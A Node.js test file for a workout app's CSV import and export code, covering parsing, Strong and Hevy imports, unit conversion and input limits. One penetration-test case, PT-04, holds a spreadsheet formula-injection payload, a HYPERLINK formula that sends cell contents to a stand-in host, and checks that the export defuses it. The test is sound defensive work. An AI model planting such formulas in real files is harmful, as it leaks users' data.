import assert from 'node:assert/strict';
import test from 'node:test';

import { bodyCsv, CSV_MAX_ROWS, csvDate, CsvError, guessGroup, mealsCsv, parseCsv, readWorkoutCsv, toCsv } from './csv.js';

const code = (c) => (e) => e instanceof CsvError && e.code === c;
const base = () => ({
  exercises: [{ id: 1, name: 'Bench Press', muscle_group: 'Chest' }],
  workouts: [{ id: 1, log_date: '2026-11-01', workout_type: 'gym', notes: 'Push, "heavy"', sets: [{ id: 1, exercise_id: 1, set_number: 1, weight_kg: 60, reps: 8, rpe: null }] }],
});

test('export writes one quoted row per set, and reads back', () => {
  const csv = toCsv(base());
  assert.match(csv, /^date,workout,exercise,muscle_group,set,weight_kg,reps,rpe,each_side\n/);
  assert.match(csv, /2026-11-01,"Push, ""heavy""",Bench Press,Chest,1,60,8,/);
  const back = readWorkoutCsv(csv);
  assert.equal(back.source, 'Tafra');
  assert.deepEqual(back.workouts[0].sets[0], { exercise: 'Bench Press', weightKg: 60, reps: 8, rpe: null });
});

test('parser handles quotes, CRLF and semicolons', () => {
  assert.deepEqual(parseCsv('a,b\r\n"x,1","y""z"\r\n'), [['a', 'b'], ['x,1', 'y"z']]);
  assert.deepEqual(parseCsv('a;b\n1,5;2\n'), [['a', 'b'], ['1,5', '2']]);
});

test('dates from Strong and Hevy', () => {
  assert.equal(csvDate('2024-03-05 07:10:00'), '2024-03-05');
  assert.equal(csvDate('5 Mar 2024, 07:10'), '2024-03-05');
  assert.equal(csvDate('soon'), null);
});

test('Strong: warm-ups and rest rows skipped, pounds converted when asked', () => {
  const strong = [
    'Date,Workout Name,Duration,Exercise Name,Set Order,Weight,Reps,Distance,Seconds,Notes,Workout Notes,RPE',
    '2024-03-05 07:10:00,Push,1h,Bench Press (Barbell),W,45,10,0,0,,,',
    '2024-03-05 07:10:00,Push,1h,Bench Press (Barbell),1,135,8,0,0,,,8',
    '2024-03-05 07:10:00,Push,1h,Bench Press (Barbell),Rest Timer,0,0,0,90,,,',
  ].join('\n');
  const kg = readWorkoutCsv(strong);
  assert.equal(kg.source, 'Strong');
  assert.equal(kg.skipped, 2);
  assert.equal(kg.workouts[0].sets[0].weightKg, 135);
  assert.equal(readWorkoutCsv(strong, { unit: 'lb' }).workouts[0].sets[0].weightKg, 61.23);
});

test('Hevy: kg column, warm-up set type skipped', () => {
  const hevy = [
    'title,start_time,end_time,description,exercise_title,superset_id,exercise_notes,set_index,set_type,weight_kg,reps,distance_km,duration_seconds,rpe',
    'Legs,"5 Mar 2024, 07:10","5 Mar 2024, 08:00",,Squat (Barbell),,,0,warmup,40,10,,,',
    'Legs,"5 Mar 2024, 07:10","5 Mar 2024, 08:00",,Squat (Barbell),,,1,normal,100,5,,,8.5',
  ].join('\n');
  const r = readWorkoutCsv(hevy);
  assert.equal(r.source, 'Hevy');
  assert.deepEqual(r.workouts[0], { date: '2024-03-05', label: 'Legs', sets: [{ exercise: 'Squat (Barbell)', weightKg: 100, reps: 5, rpe: 8.5 }] });
});

test('unknown files are refused', () => {
  assert.throws(() => readWorkoutCsv('foo,bar\n1,2'), code('unknown'));
});

test('body and meal CSVs', () => {
  assert.equal(bodyCsv({ body_logs: [{ log_date: '2026-11-01', weight_kg: 82, waist_cm: 90 }] }), 'date,weight_kg,waist_cm,chest_cm,arm_cm,hips_cm,thigh_cm,sleep_hours\n2026-11-01,82,90,,,,,\n');
  assert.match(mealsCsv({ meal_logs: [{ log_date: '2026-11-01', meal_slot: 'lunch', completed: true, option_key: 'option_a' }] }), /2026-11-01,lunch,yes,option_a,,,,\n$/);
  assert.match(mealsCsv({ meal_logs: [{ log_date: '2026-11-02', meal_slot: 'dinner', completed: true, option_key: null, custom: { name: 'Pizza', kcal: 900, protein: 30 } }] }), /2026-11-02,dinner,yes,,,Pizza,900,30\n$/);
});

test('pentest PT-04: cells a spreadsheet would run as formulas come out as text', () => {
  const d = base();
  d.exercises[0].name = '=HYPERLINK("https://x.example/?d="&A1,"hi")';
  d.workouts[0].notes = '@SUM(1+1)';
  const csv = toCsv(d);
  assert.equal(/(^|,)"?[=@+]/m.test(csv), false, csv);
  assert.match(csv, /'=HYPERLINK/);
  assert.match(csv, /'@SUM/);
  // A plain negative number stays a number.
  d.workouts[0].sets[0].weight_kg = -5;
  assert.match(toCsv(d), /,-5,/);
});

test('pentest PT-05: a workout CSV has size, row and name limits', () => {
  const head = 'Date,Workout Name,Exercise Name,Set Order,Weight,Reps\n';
  const row = '2026-11-01 07:00:00,Push,Bench Press,1,50,5\n';
  assert.throws(() => readWorkoutCsv(head + row.repeat(CSV_MAX_ROWS + 1)), code('rows'));
  const long = readWorkoutCsv(`${head}2026-11-01 07:00:00,${'P'.repeat(500)},${'B'.repeat(500)},1,50,5\n`);
  assert.equal(long.workouts[0].label.length, 120);
  assert.equal(long.workouts[0].sets[0].exercise.length, 120);
});

test('cardio CSV: one row per cardio session, distance from speed x time', async () => {
  const { cardioCsv } = await import('./csv.js');
  const data = { workouts: [
    { id: 2, log_date: '2026-12-02', workout_type: 'cardio', duration_min: 30, notes: 'Treadmill', session_rpe: 6, cardio: { speed_kmh: 6, incline_pct: 5 }, sets: [] },
    { id: 1, log_date: '2026-12-01', workout_type: 'padel', duration_min: 60, notes: 'Padel', sets: [] },
  ] };
  assert.equal(cardioCsv(data), 'date,session,minutes,speed_kmh,incline_pct,distance_km,effort\n2026-12-02,Treadmill,30,6,5,3,6\n');
});

test('the unit: the row, then the header, then ask', () => {
  const strong = (head, ...rows) => [`Date,Workout Name,Exercise Name,Set Order,${head},Reps`, ...rows].join('\n');
  const kg = (r) => r.workouts.flatMap((w) => w.sets.map((s) => s.weightKg));
  const mixed = readWorkoutCsv(strong('Weight,Weight Unit', '2024-03-05,Push,Bench,1,100,lb,5', '2024-03-05,Push,Bench,2,100,kg,5'));
  assert.deepEqual([kg(mixed), mixed.asksUnit], [[45.36, 100], false]);
  assert.deepEqual(kg(readWorkoutCsv(strong('Weight (kg)', '2024-03-05,Push,Bench,1,100,5'))), [100], 'was read as 0');
  assert.deepEqual(kg(readWorkoutCsv(strong('Weight (lbs)', '2024-03-05,Push,Bench,1,100,5'), { unit: 'kg' })), [45.36], 'the header wins over the picker');
  const bare = strong('Weight', '2024-03-05,Push,Bench,1,100,5');
  assert.equal(readWorkoutCsv(bare).asksUnit, true);
  assert.deepEqual(kg(readWorkoutCsv(bare, { unit: 'lb' })), [45.36]);
  assert.equal(readWorkoutCsv(strong('Weight', '2024-03-05,Push,Push-up,1,,12')).asksUnit, false, 'no weights, nothing to ask');
  assert.throws(() => readWorkoutCsv(strong('Weight (stone)', '2024-03-05,Push,Bench,1,10,5')), code('unit'));
  assert.equal(readWorkoutCsv(strong('Weight,Weight Unit', '2024-03-05,Push,Bench,1,10,st,5')).skipped, 1);
  const hevy = 'title,start_time,exercise_title,set_type,weight_lbs,reps\nLegs,"5 Mar 2024, 07:10",Squat,normal,100,5';
  assert.deepEqual([kg(readWorkoutCsv(hevy)), readWorkoutCsv(hevy).asksUnit], [[45.36], false]);
});

test('impossible days and numbers are left out', () => {
  const rows = ['2026-12-25,A,1,50,5', '2026-02-30,A,1,50,5', '1969-01-01,A,1,50,5', '2026-12-24,A,1,5000,5', '2026-12-24,A,1,-5,5', '2026-12-24,A,1,50,0.4', '2026-12-24,A,1,50,5'];
  const r = readWorkoutCsv(['Date,Exercise Name,Set Order,Weight (kg),Reps', ...rows].join('\n'), { today: '2026-12-24' });
  assert.deepEqual([r.workouts.length, r.workouts[0].sets.length, r.skipped], [1, 1, 6]);
});

test('leg machines go to Legs', () => {
  for (const n of ['Leg Curl', 'Seated Leg Curl (Machine)', 'Leg Extension']) assert.equal(guessGroup(n), 'Legs', n);
  const want = { Arms: ['Bicep Curl', 'Triceps Extension', 'Overhead Triceps Extension'], Shoulders: ['Lateral Raise (Dumbbell)', 'Lateral Dumbbell Raise', 'Reverse Fly', 'Overhead Press (Barbell)'], Legs: ['Back Squat', 'Glute Kickback', 'Hip Abductor (Machine)', 'Hip Thrust'], Chest: ['Cable Crossover', 'Incline Press (Dumbbell)', 'Bench Press (Barbell)', 'Chest Fly'], Back: ['Lat Pulldown (Cable)', 'Bent Over Row (Barbell)', 'Pull Up', 'Deadlift (Barbell)', 'Back Extension'], Core: ['Hanging Leg Raise', 'Cable Crunch', 'Ab Wheel'] };
  for (const [g, names] of Object.entries(want)) for (const n of names) assert.equal(guessGroup(n), g, n);
});

test('grouped numbers are read whole, and half numbers not at all', () => {
  const kg = (w) => readWorkoutCsv(`Date,Exercise Name,Weight (kg),Reps\n2024-03-05,A,"${w}",5`).workouts[0]?.sets[0].weightKg;
  assert.deepEqual(['102.5', '102,5', '1,000', '1.000,0', '60 kg', 'x', ''].map(kg), [102.5, 102.5, 1000, 1000, undefined, undefined, 0]);
});

test('two workouts on one day stay two, morning first', () => {
  const r = readWorkoutCsv(['title,start_time,exercise_title,weight_kg,reps', 'Gym,"5 Mar 2024, 18:00",Bench,80,5', 'Gym,"5 Mar 2024, 07:00",Bench,60,5'].join('\n'));
  assert.deepEqual(r.workouts.map((w) => w.sets[0].weightKg), [60, 80]);
});
